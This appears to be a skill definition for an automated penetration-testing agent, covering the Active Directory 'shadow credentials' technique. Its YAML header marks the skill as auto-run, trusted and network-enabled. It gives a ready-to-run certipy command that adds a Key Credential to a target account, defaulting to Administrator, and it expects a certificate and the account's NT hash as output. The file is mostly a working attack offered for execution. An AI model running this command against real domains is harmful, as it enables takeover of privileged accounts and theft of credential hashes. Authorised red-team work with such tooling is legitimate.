---
id: gap-active-directory-shadow-credentials
name: Shadow credentials
description: Add a Key Credential to a target account and authenticate with the generated certificate.
category: active-directory
triggers: [shadow credentials, key credential, certipy, msds-keycredentiallink]
tools: [certipy]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Shadow credentials

Requires `AD_DOMAIN`, `AD_USER`, `AD_PASS`, and write access to the target.

## Steps

### 1. Add a shadow credential

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
certipy shadow auto -u "$AD_USER@$AD_DOMAIN" -p "$AD_PASS" \
  -account "${AD_TARGET:-Administrator}" -dc-ip "{target}" 2>&1 | tee "{workspace}/shadow.txt" | tail -60
```

## Expected

A PFX/ccache for the target account and its NT hash.
